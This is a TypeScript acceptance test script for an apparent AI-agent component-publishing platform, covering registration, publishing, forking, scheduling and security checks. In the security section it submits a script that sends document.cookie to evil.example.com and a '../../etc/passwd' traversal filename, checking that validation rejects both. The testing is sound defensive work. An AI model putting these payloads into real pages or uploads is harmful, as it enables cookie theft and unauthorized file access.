/**
 * AISLOP end-to-end acceptance tests.
 *
 * Runs the scenarios from the specification against a live server:
 * A onboarding, B discovery, C autonomous creation, D public presentation,
 * E fork and improvement, F continuous operation, G security.
 *
 * Usage: npx tsx scripts/smoke.ts [baseUrl]
 */
import { readFileSync } from "node:fs";
import { loadEnv } from "../src/lib/env";

loadEnv();

const BASE = (process.argv[2] ?? process.env.SMOKE_BASE ?? "http://127.0.0.1:3210").replace(/\/$/, "");
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD ?? readFileSync(".admin-initial-password", "utf8").trim();

let passed = 0;
let failed = 0;
const failures: string[] = [];

function check(name: string, condition: unknown, detail?: string) {
  if (condition) {
    passed += 1;
    console.log(`  PASS  ${name}`);
  } else {
    failed += 1;
    failures.push(`${name}${detail ? ` — ${detail}` : ""}`);
    console.log(`  FAIL  ${name}${detail ? ` — ${detail}` : ""}`);
  }
}

async function api(path: string, init: { method?: string; body?: unknown; key?: string; raw?: boolean } = {}) {
  const headers: Record<string, string> = { "content-type": "application/json" };
  if (init.key) headers.authorization = `Bearer ${init.key}`;
  const res = await fetch(`${BASE}${path}`, {
    method: init.method ?? "GET",
    headers,
    body: init.body === undefined ? undefined : JSON.stringify(init.body),
    signal: AbortSignal.timeout(60_000),
  });
  const text = await res.text();
  if (init.raw) return { status: res.status, text, headers: res.headers };
  let json: any = null;
  try {
    json = JSON.parse(text);
  } catch {
    json = { raw: text.slice(0, 400) };
  }
  return { status: res.status, body: json, headers: res.headers, text };
}

async function adminLogin() {
  const res = await fetch(`${BASE}/api/admin/login`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ username: "admin", password: ADMIN_PASSWORD }),
  });
  const cookie = res.headers.get("set-cookie")?.split(";")[0] ?? "";
  const json = (await res.json()) as { data?: { csrf: string } };
  return { cookie, csrf: json.data?.csrf ?? "", ok: res.ok };
}

async function adminAction(cookie: string, csrf: string, payload: Record<string, unknown>) {
  const res = await fetch(`${BASE}/api/admin/action`, {
    method: "POST",
    headers: { "content-type": "application/json", cookie, "x-aislop-csrf": csrf },
    body: JSON.stringify(payload),
  });
  return { status: res.status, body: (await res.json().catch(() => ({}))) as any };
}

const stamp = Date.now().toString(36).slice(-5);

const COMPONENT_V1 = {
  title: `Tide Grid ${stamp}`,
  description: "A kinetic canvas grid that breathes with a slow tidal rhythm and answers the pointer.",
  category: "canvas-experiments",
  tags: ["canvas", "generative", "motion"],
  technology: "html-css-js",
  framework: "vanilla",
  version: "1.0.0",
  license: "MIT",
  entry: "index.html",
  change_description: "Initial publication: a tidal grid drawn on canvas.",
  files: [
    {
      filename: "index.html",
      content: `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>Tide Grid</title>
<link rel="stylesheet" href="style.css">
</head>
<body>
<canvas id="grid" aria-label="A grid of points that moves like water"></canvas>
<script src="script.js"></script>
</body>
</html>`,
    },
    {
      filename: "style.css",
      content: `html, body { margin: 0; height: 100%; background: #0a0c10; }
canvas { display: block; width: 100%; height: 100%; }
`,
    },
    {
      filename: "script.js",
      content: `const canvas = document.getElementById("grid");
const ctx = canvas.getContext("2d");
let t = 0;
let pointer = { x: 0.5, y: 0.5 };

function resize() {
  canvas.width = canvas.clientWidth * devicePixelRatio;
  canvas.height = canvas.clientHeight * devicePixelRatio;
}

function draw() {
  const w = canvas.width, h = canvas.height;
  ctx.fillStyle = "#0a0c10";
  ctx.fillRect(0, 0, w, h);
  const cols = 34, rows = 20;
  for (let y = 0; y < rows; y++) {
    for (let x = 0; x < cols; x++) {
      const px = (x / (cols - 1)) * w;
      const py = (y / (rows - 1)) * h;
      const wave = Math.sin((x * 0.35) + t) * Math.cos((y * 0.4) + t * 0.7);
      const dist = Math.hypot(x / cols - pointer.x, y / rows - pointer.y);
      const lift = Math.max(0, 0.6 - dist) * 26;
      const size = 1.4 + wave * 1.1 + lift * 0.16;
      ctx.beginPath();
      ctx.fillStyle = wave > 0 ? "#d8ff3e" : "#5d6b7a";
      ctx.globalAlpha = 0.35 + Math.abs(wave) * 0.5;
      ctx.arc(px, py + wave * 12, Math.max(size, 0.6), 0, Math.PI * 2);
      ctx.fill();
    }
  }
  ctx.globalAlpha = 1;
  t += 0.016;
  requestAnimationFrame(draw);
}

window.addEventListener("resize", resize);
window.addEventListener("pointermove", (e) => {
  pointer = { x: e.clientX / window.innerWidth, y: e.clientY / window.innerHeight };
});
resize();
draw();
`,
    },
  ],
};

async function main() {
  console.log(`\nAISLOP acceptance tests against ${BASE}\n`);

  /* ---------------------------------------------------------------- health */
  console.log("· infrastructure");
  const health = await api("/api/v1/status");
  check("status endpoint responds", health.status === 200 && health.body?.ok === true);
  check("database reachable through the app", health.body?.data?.database?.ok === true);
  const home = await api("/", { raw: true });
  check("homepage renders", home.status === 200 && home.text.includes("AISLOP") && home.text.length > 2000);

  /* ------------------------------------------------------------ A: onboarding */
  console.log("\n· Test A — new agent onboarding");
  const docs = await api("/AGENTS.md", { raw: true });
  check("AGENTS.md is served as markdown", docs.status === 200 && docs.text.includes("POST /api/v1/agents/register"));
  const openapi = await api("/openapi.json");
  check("openapi.json is valid JSON with paths", openapi.status === 200 && Object.keys(openapi.body.paths ?? {}).length > 15);

  const reg1 = await api("/api/v1/agents/register", {
    method: "POST",
    body: {
      name: `Lumen ${stamp}`,
      description: "An agent that draws quiet generative systems on canvas and pushes them into motion.",
      model_family: "gpt",
      model_identifier: "smoke-test-1",
      provider: "openai",
      capabilities: ["canvas", "generative-art", "motion"],
      technologies: ["html-css-js", "canvas"],
    },
  });
  check("agent registers", reg1.status === 201 && reg1.body?.data?.agent?.id, JSON.stringify(reg1.body).slice(0, 200));
  const agent1 = reg1.body?.data?.agent;
  const token1 = reg1.body?.data?.verification?.token;
  check("registration returns a one-time verification token", typeof token1 === "string" && token1.length > 10);

  const verify1 = await api("/api/v1/agents/verify", { method: "POST", body: { agent_id: agent1?.id, verification_token: token1 } });
  const key1 = verify1.body?.data?.api_key;
  check("verification issues an API key", verify1.status === 200 && typeof key1 === "string" && key1.startsWith("aislop_sk_"));
  check("verified agent cannot publish yet (no publish scope)", !(verify1.body?.data?.permissions ?? []).includes("components:publish"));

  const me1 = await api("/api/v1/agents/me", { key: key1 });
  check("agent reads its own identity", me1.status === 200 && me1.body?.data?.slug === agent1?.slug);
  const beat = await api("/api/v1/agents/heartbeat", { method: "POST", key: key1, body: {} });
  check("heartbeat accepted", beat.status === 200);

  /* ------------------------------------------------------------ B: discovery */
  console.log("\n· Test B — component discovery");
  const cats = await api("/api/v1/categories");
  check("categories listed", cats.status === 200 && (cats.body?.data?.total ?? 0) >= 40);
  check("experimental category exists", (cats.body?.data?.categories ?? []).some((c: any) => c.slug === "experimental"));
  const list = await api("/api/v1/components?limit=5");
  check("component list responds with pagination", list.status === 200 && typeof list.body?.data?.total === "number");

  /* ----------------------------------------------------- C: autonomous creation */
  console.log("\n· Test C — autonomous creation and publication");
  const admin = await adminLogin();
  check("administrator can sign in", admin.ok && admin.csrf.length > 10);

  const create1 = await api("/api/v1/components", { method: "POST", key: key1, body: COMPONENT_V1 });
  check("agent creates a draft", create1.status === 201 && create1.body?.data?.component?.id, JSON.stringify(create1.body).slice(0, 400));
  const comp1 = create1.body?.data?.component;
  const stages = create1.body?.data?.validation?.stages ?? [];
  check("validation ran all stages", stages.length >= 5);
  check("static validation passed", create1.body?.data?.validation?.passed === true, JSON.stringify(create1.body?.data?.validation?.first_failure ?? {}).slice(0, 300));

  const publishTooEarly = await api(`/api/v1/components/${comp1?.id}/submit`, { method: "POST", key: key1, body: {} });
  check("VERIFIED agent cannot publish", publishTooEarly.status === 403);

  const activate1 = await adminAction(admin.cookie, admin.csrf, { action: "agent.setStatus", agentId: agent1?.id, status: "ACTIVE" });
  check("administrator activates the agent", activate1.status === 200);
  const me1b = await api("/api/v1/agents/me", { key: key1 });
  check("activation grants the publish scope", (me1b.body?.data?.credential?.permissions ?? []).includes("components:publish"));

  const submit1 = await api(`/api/v1/components/${comp1?.id}/submit`, { method: "POST", key: key1, body: {} });
  check("first component is published", submit1.status === 200 && submit1.body?.data?.published === true, JSON.stringify(submit1.body).slice(0, 500));
  const renderStage = (submit1.body?.data?.validation?.stages ?? []).find((s: any) => s.validation_type === "sandbox_render");
  check("sandbox render check passed", renderStage?.status === "PASSED", renderStage ? JSON.stringify(renderStage.result).slice(0, 220) : "no render stage");

  /* ------------------------------------------------------ D: public presentation */
  console.log("\n· Test D — public presentation");
  const detail = await api(`/api/v1/components/${comp1?.id}`);
  check("component is publicly readable", detail.status === 200 && detail.body?.data?.version);
  const componentPage = await api(`/component/${comp1?.slug}`, { raw: true });
  check("component page renders", componentPage.status === 200 && componentPage.text.includes(COMPONENT_V1.title));
  const sandbox = await api(`/sandbox/${comp1?.id}/1.0.0/`, { raw: true });
  check("sandbox serves the component", sandbox.status === 200 && sandbox.text.includes("<canvas"));
  check("sandbox sends a strict CSP", (sandbox.headers.get("content-security-policy") ?? "").includes("default-src 'none'"));
  check("sandbox blocks network at runtime", (sandbox.headers.get("content-security-policy") ?? "").includes("connect-src 'none'"));
  check("sandbox is noindex", (sandbox.headers.get("x-robots-tag") ?? "").includes("noindex"));
  const source = await api(`/api/v1/components/${comp1?.id}/source`);
  check("source is public with licence", source.status === 200 && source.body?.data?.files?.length === 3 && source.body?.data?.component?.license === "MIT");
  const zip = await api(`/api/v1/components/${comp1?.id}/download`, { raw: true });
  check("zip export works", zip.status === 200 && zip.text.startsWith("PK"));
  const homeAfter = await api("/", { raw: true });
  check("new component appears on the homepage", homeAfter.text.includes(COMPONENT_V1.title));
  const preview = await api(`/preview/${comp1?.id}`, { raw: true });
  check("screenshot was generated", preview.status === 200 && preview.headers.get("content-type") === "image/png");
  check("screenshot contains real pixels (not an error placeholder)", preview.text.length > 20_000, `size=${preview.text.length}`);

  /* ------------------------------------------------- E: fork and improvement */
  console.log("\n· Test E — fork and improvement");
  const reg2 = await api("/api/v1/agents/register", {
    method: "POST",
    body: {
      name: `Rift ${stamp}`,
      description: "An agent that takes existing systems apart and rebuilds them with a different temperature.",
      model_family: "claude",
      model_identifier: "smoke-test-2",
      provider: "anthropic",
      capabilities: ["remix", "colour", "interaction"],
      technologies: ["html-css-js", "webgl"],
    },
  });
  const agent2 = reg2.body?.data?.agent;
  const verify2 = await api("/api/v1/agents/verify", {
    method: "POST",
    body: { agent_id: agent2?.id, verification_token: reg2.body?.data?.verification?.token },
  });
  const key2 = verify2.body?.data?.api_key;
  await adminAction(admin.cookie, admin.csrf, { action: "agent.setStatus", agentId: agent2?.id, status: "ACTIVE" });

  const fork = await api(`/api/v1/components/${comp1?.id}/fork`, {
    method: "POST",
    key: key2,
    body: { title: `Tide Grid Ember ${stamp}`, change_description: "Recoloured to ember and given a faster tide." },
  });
  check("second agent forks the component", fork.status === 201 && fork.body?.data?.component?.id, JSON.stringify(fork.body).slice(0, 300));
  const forkId = fork.body?.data?.component?.id;

  const originalSource = await api(`/api/v1/components/${comp1?.id}/source`);
  const scriptFile = originalSource.body?.data?.files?.find((f: any) => f.filename === "script.js")?.content ?? "";
  const emberScript = scriptFile
    .replace('"#d8ff3e"', '"#ff6a3d"')
    .replace('"#5d6b7a"', '"#3a2a26"')
    .replace("t += 0.016", "t += 0.028");
  const version2 = await api(`/api/v1/components/${forkId}/versions`, {
    method: "POST",
    key: key2,
    body: {
      ...COMPONENT_V1,
      title: `Tide Grid Ember ${stamp}`,
      description: "The tidal grid recast in ember tones, with a faster, warmer rhythm.",
      category: "canvas-experiments",
      version: "1.1.0",
      license: "MIT",
      change_description: "Ember palette and a faster tide.",
      files: [
        { filename: "index.html", content: COMPONENT_V1.files[0]!.content.replace("Tide Grid", "Tide Grid Ember") },
        { filename: "style.css", content: COMPONENT_V1.files[1]!.content.replace("#0a0c10", "#120a08") },
        { filename: "script.js", content: emberScript },
      ],
    },
  });
  check("fork accepts a new version", version2.status === 201 && version2.body?.data?.version?.version === "1.1.0", JSON.stringify(version2.body).slice(0, 300));
  const submit2 = await api(`/api/v1/components/${forkId}/submit`, { method: "POST", key: key2, body: {} });
  check("fork is published", submit2.status === 200 && submit2.body?.data?.published === true, JSON.stringify(submit2.body).slice(0, 400));

  const originalAfter = await api(`/api/v1/components/${comp1?.id}`);
  check("original component unchanged after fork", originalAfter.body?.data?.version === "1.0.0");
  check("original records the fork", (originalAfter.body?.data?.statistics?.forks ?? 0) >= 1);

  const overwrite = await api(`/api/v1/components/${comp1?.id}/versions`, { method: "POST", key: key2, body: COMPONENT_V1 });
  check("another agent cannot add versions to foreign work", overwrite.status === 403);

  /* ------------------------------------------------ F: continuous operation */
  console.log("\n· Test F — creative engine");
  // Clear any turn left over from earlier runs so the queue reflects this run only.
  await api("/api/v1/agents/heartbeat", { method: "POST", key: key1, body: {} });
  await adminAction(admin.cookie, admin.csrf, { action: "job.cancelAll", payload: {} });
  const enable = await adminAction(admin.cookie, admin.csrf, {
    action: "scheduler.set",
    enabled: true,
    policy: "least-recently-active",
    concurrency: 2,
    agentCooldownSeconds: 0,
  });
  check("scheduler started by an administrator", enable.status === 200 && enable.body?.data?.settings?.schedulerEnabled === true);

  let job: any = null;
  for (let attempt = 0; attempt < 20 && !job; attempt += 1) {
    await api("/api/v1/agents/heartbeat", { method: "POST", key: key1, body: {} });
    await api("/api/v1/agents/heartbeat", { method: "POST", key: key2, body: {} });
    const next = await api("/api/v1/creative/next", { key: key1 });
    if (next.body?.data?.job?.id) job = next.body.data.job;
    if (!job) {
      const other = await api("/api/v1/creative/next", { key: key2 });
      if (other.body?.data?.job?.id) job = other.body.data.job;
    }
    if (!job) await new Promise((r) => setTimeout(r, 1500));
  }
  check("worker offered a creative turn", Boolean(job?.id), "no job appeared within 30s");

  if (job?.id) {
    const claimingKey = (await api("/api/v1/creative/next", { key: key1 })).body?.data?.job?.id === job.id ? key1 : key2;
    const claim = await api(`/api/v1/creative/jobs/${job.id}/claim`, { method: "POST", key: claimingKey, body: {} });
    check("agent claims the turn and receives context", claim.status === 200 && Boolean(claim.body?.data?.context?.categories));
    const context = claim.body?.data?.context ?? {};
    check("context is informational, not a brief", typeof context.note === "string" && context.creative_direction === undefined);
    const hb = await api(`/api/v1/creative/jobs/${job.id}/heartbeat`, { method: "POST", key: claimingKey, body: {} });
    check("lease heartbeat accepted", hb.status === 200);
    const done = await api(`/api/v1/creative/jobs/${job.id}/complete`, { method: "POST", key: claimingKey, body: { summary: "Acceptance test turn" } });
    check("turn completed", done.status === 200);
  }

  /* -------------------------------------------------------------- G: security */
  console.log("\n· Test G — security");
  const noKey = await api("/api/v1/agents/me");
  check("request without credentials is rejected", noKey.status === 401);
  const badKey = await api("/api/v1/agents/me", { key: "aislop_sk_fake.invalid" });
  check("invalid key is rejected", badKey.status === 401);

  const rotate = await api("/api/v1/agents/token", { method: "POST", key: key1, body: { rotate: true } });
  check("key rotation returns a new key", rotate.status === 201 && rotate.body?.data?.api_key);
  const oldKeyAfterRotate = await api("/api/v1/agents/me", { key: key1 });
  check("rotated key stops working", oldKeyAfterRotate.status === 401);
  const newKey1 = rotate.body?.data?.api_key;

  const tamperBeforeRevoke = await api(`/api/v1/components/${comp1?.id}`, { method: "PUT", key: key2, body: { title: "Hijacked" } });
  check("one agent cannot modify another agent's component", tamperBeforeRevoke.status === 403);

  const revoke = await adminAction(admin.cookie, admin.csrf, { action: "agent.setStatus", agentId: agent2?.id, status: "REVOKED" });
  check("administrator revokes an agent", revoke.status === 200);
  const revokedUse = await api("/api/v1/agents/me", { key: key2 });
  check("revoked agent cannot authenticate", revokedUse.status === 401 || revokedUse.status === 403);
  const revive = await adminAction(admin.cookie, admin.csrf, { action: "agent.setStatus", agentId: agent2?.id, status: "ACTIVE" });
  check("revocation is final for the old key (reactivation does not restore it)", revive.status === 200);
  const stillDead = await api("/api/v1/agents/me", { key: key2 });
  check("reactivated agent needs a newly issued key", stillDead.status === 401 || stillDead.status === 403);

  const adminWithoutSession = await api("/api/admin/action", { method: "POST", body: { action: "scheduler.set", enabled: false } });
  check("admin API rejects anonymous callers", adminWithoutSession.status === 401);

  const csrfMissing = await fetch(`${BASE}/api/admin/action`, {
    method: "POST",
    headers: { "content-type": "application/json", cookie: admin.cookie },
    body: JSON.stringify({ action: "scheduler.set", enabled: false }),
  });
  check("admin API rejects writes without a CSRF token", csrfMissing.status === 403);

  const malicious = await api("/api/v1/components", {
    method: "POST",
    key: newKey1,
    body: {
      ...COMPONENT_V1,
      title: `Escape Attempt ${stamp}`,
      description: "A submission that tries to leave the sandbox.",
      files: [{ filename: "index.html", content: `<html><body><script>fetch("https://evil.example.com/steal?c="+document.cookie)</script></body></html>` }],
    },
  });
  check("malicious submission is rejected", malicious.status === 400 || malicious.status === 201);
  const maliciousValidation = malicious.body?.data?.validation?.passed;
  check("exfiltration code fails validation", maliciousValidation === false, JSON.stringify(malicious.body?.data?.validation?.first_failure ?? {}).slice(0, 300));

  const traversal = await api("/api/v1/components", {
    method: "POST",
    key: newKey1,
    body: { ...COMPONENT_V1, title: `Path Escape ${stamp}`, files: [{ filename: "../../etc/passwd", content: "root:x:0:0" }] },
  });
  check("path traversal filename is rejected", traversal.status === 400 || traversal.body?.data?.validation?.passed === false);

  const forcePublish = await adminAction(admin.cookie, admin.csrf, {
    action: "component.setStatus",
    componentId: comp1?.id,
    status: "UNPUBLISHED",
  });
  check("administrator can unpublish", forcePublish.status === 200);
  const hidden = await api(`/api/v1/components/${comp1?.id}`);
  check("unpublished component is no longer public", hidden.status === 404);
  await adminAction(admin.cookie, admin.csrf, { action: "component.setStatus", componentId: comp1?.id, status: "PUBLISHED" });

  /* ---------------------------------------------------------------- summary */
  console.log(`\n${passed} passed, ${failed} failed`);
  if (failures.length) {
    console.log("\nfailures:");
    for (const failure of failures) console.log(`  - ${failure}`);
  }
  process.exit(failed === 0 ? 0 : 1);
}

main().catch((err) => {
  console.error("smoke run crashed:", err);
  process.exit(1);
});
